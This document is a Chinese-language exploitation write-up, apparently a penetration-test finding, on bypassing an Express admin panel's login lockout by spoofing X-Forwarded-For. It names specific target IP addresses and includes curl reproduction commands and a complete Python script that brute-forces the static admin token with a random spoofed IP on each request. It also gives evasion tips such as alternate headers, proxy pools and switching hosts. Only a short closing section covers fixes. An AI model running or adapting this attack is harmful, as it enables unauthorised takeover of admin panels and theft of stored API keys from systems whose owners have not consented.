# Express 管理后台登录锁定按 X-Forwarded-For 计数：伪造 XFF 绕过 900 秒锁定，无限次在线验证静态管理口令

## 0. 适用面（换目标怎么认）
- Node.js/Express 管理后台，`X-Powered-By: Express`，鉴权只用单一静态头（本例 `X-Admin-Token`）。
- 失败响应：`HTTP 401 {"code":401,"message":"管理口令不正确"}`。
- 触发阈值后：`HTTP 429 {"code":429,"message":"管理后台登录错误次数过多，请 900 秒后再试"}`。
- 关键前提：应用 `app.set('trust proxy', true)`（或 `trust proxy` 配成任意来源），`req.ip` / `req.ips[0]` 直接取客户端可控的 `X-Forwarded-For`。
- 常见入口：`/api/admin/stats`、`/api/admin/config`、`/api/admin/moderations`（GET 即可触发鉴权）。
- 同族平台会同时监听多台机（本例 bate=43.138.136.83、api=101.33.236.64，同一套应用）。

## 1. 漏洞原理
1. 失败计数键是 `req.ip`；
2. `trust proxy` 开启后，`req.ip` 取 `X-Forwarded-For` 最左（或首个不可信）地址；
3. 请求头完全由客户端控制 → 每个伪造 IP 都是一个新的计数桶，5 次配额无限刷新；
4. 结论：900 秒锁定只锁“某个伪造 IP”，对攻击者不构成限制，静态管理口令可被在线字典无限验证。

## 2. 前置条件
- 目标 9238/tcp 可访问，无需任何凭据。
- 执行机若走 HTTP 代理，curl 必须 `--noproxy '*'`（否则 XFF 可能被代理层改写/追加，计数表现会变）。

## 3. 命令行复现（先证明锁定存在，再证明可绕过）

```bash
H=43.138.136.83; P=9238

# 3.1 指纹：401 而不是 404，说明接口存在且鉴权生效
curl -sS --noproxy '*' -i "http://$H:$P/api/admin/stats" -H 'X-Admin-Token: test'
# 期望 HTTP/1.1 401 + {"code":401,"message":"管理口令不正确"}

# 3.2 固定同一个伪造 IP 连打 6 次：前 5 次 401，第 6 次 429
for i in 1 2 3 4 5 6; do
  printf "try%s -> " "$i"
  curl -sS --noproxy '*' -o /tmp/b.txt -w '%{http_code} ' \
    "http://$H:$P/api/admin/stats" \
    -H "X-Admin-Token: u$i" -H 'X-Forwarded-For: 10.99.7.7'
  cat /tmp/b.txt; echo
done
# 实测：try1-5 = 401 {"code":401,"message":"管理口令不正确"}
#       try6   = 429 {"code":429,"message":"管理后台登录错误次数过多，请 900 秒后再试"}

# 3.3 只换 XFF，立刻脱离锁定并重新拿到 5 次配额
curl -sS --noproxy '*' -i "http://$H:$P/api/admin/stats" \
  -H 'X-Admin-Token: eee' -H 'X-Forwarded-For: 10.99.8.8'
# 期望：又是 401，而不是 429
```

## 4. 批量在线验证脚本（每请求随机 XFF）

```python
#!/usr/bin/env python3
# pip install requests
import random, sys, time, requests

BASE = "http://43.138.136.83:9238/api/admin/stats"   # 换目标改这里
DICT = sys.argv[1] if len(sys.argv) > 1 else "passwords.txt"

s = requests.Session()
s.trust_env = False          # 关键：不走环境代理，避免 XFF 被代理改写
s.headers.update({"User-Agent": "Mozilla/5.0", "Accept": "*/*"})

def fake_ip():
    return "10.%d.%d.%d" % (random.randint(0,255), random.randint(0,255), random.randint(1,254))

hit = 0
for i, pw in enumerate(open(DICT, encoding="utf-8", errors="ignore"), 1):
    pw = pw.rstrip("\n")
    if not pw: continue
    h = {"X-Admin-Token": pw, "X-Forwarded-For": fake_ip()}
    try:
        r = s.get(BASE, headers=h, timeout=8)
    except Exception as e:
        print("ERR", pw, e); time.sleep(1); continue
    if r.status_code == 200 or (r.status_code != 401 and r.status_code != 429):
        print("[HIT?] %s -> HTTP %s %s" % (pw, r.status_code, r.text[:300]))
        hit += 1
    if i % 200 == 0:
        print("... %d tried, hits=%d" % (i, hit))
    time.sleep(0.05)
print("done, hits=%d" % hit)
```

判读：
- 全程 **没有 429** = 锁定已绕过；
- 返回 200 或响应体不再是 `管理口令不正确` = 口令命中；
- 命中后立即用同一 token 打 `/api/admin/config`、`/api/admin/stats`、`/api/admin/moderations` 确认权限。

## 5. 判定成立的三条（全中才落 finding）
1. 固定同一 XFF 连续失败到阈值后出现 429；
2. 仅更换 XFF 值立即恢复 401（计数桶被重置）；
3. 大字典 + 每请求随机 XFF 连续跑，全程无 429（本例 7700+ 次）。

## 6. 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 固定/轮换 XFF 都是同样计数，换头无效果 | 未开 `trust proxy`，或前置 nginx 覆盖了 `X-Forwarded-For` | 试 `X-Real-IP`、`Forwarded: for=`、`CF-Connecting-IP`、`True-Client-IP`；不行就上真实代理池换出口 IP |
| 所有请求都 429 | 该 XFF 桶已被锁；或服务按全局计数 | 换 XFF 值再试；仍 429 则等 900s 或换另一台（bate/api） |
| 请求被代理篡改 | 本机 HTTP 代理 | `curl --noproxy '*'`；Python 脚本 `session.trust_env=False` |
| 401 但请求很慢/超时 | 目标限连接数 | 降并发、加 sleep，单线程足够 |
| 端口不通 | 安全组/掩码 | 先 `nmap -p 9238` 或 `nc -vz` 确认；同套服务常在另一台机也开着 |
| 429 消息里秒数不同 | 目标另一版本阈值/时长不同 | 以实际回显为准，方法不变 |

## 7. 影响与边界
- 影响：单一静态 `X-Admin-Token` 可被不限速在线字典验证；命中即可接管管理面（读配置含 accessKey/arkApiKey、审核记录，改配置）。
- 附带 DoS：攻击者对固定伪造 IP 触发锁定无意义，但若服务存在“按全局/真实 IP”锁定路径，匿名者反复打错可锁死管理员入口，需单独确认计数维度。
- 同一目标的未授权暴露条目（`moderation-admin-9238-unauth-admin-config-leak`）描述的是 `/admin` 页面与内部接口/字段泄露、且当时把锁定当成限制；本条是绕过该锁定的利用方法，两者互补。
- 修复要点（供对照）：不要信任客户端 XFF（`trust proxy` 限定可信代理网段）；锁定键改用服务端真实连接 IP + 账号维度；对静态共享口令加多因素或改成每管理员独立账号。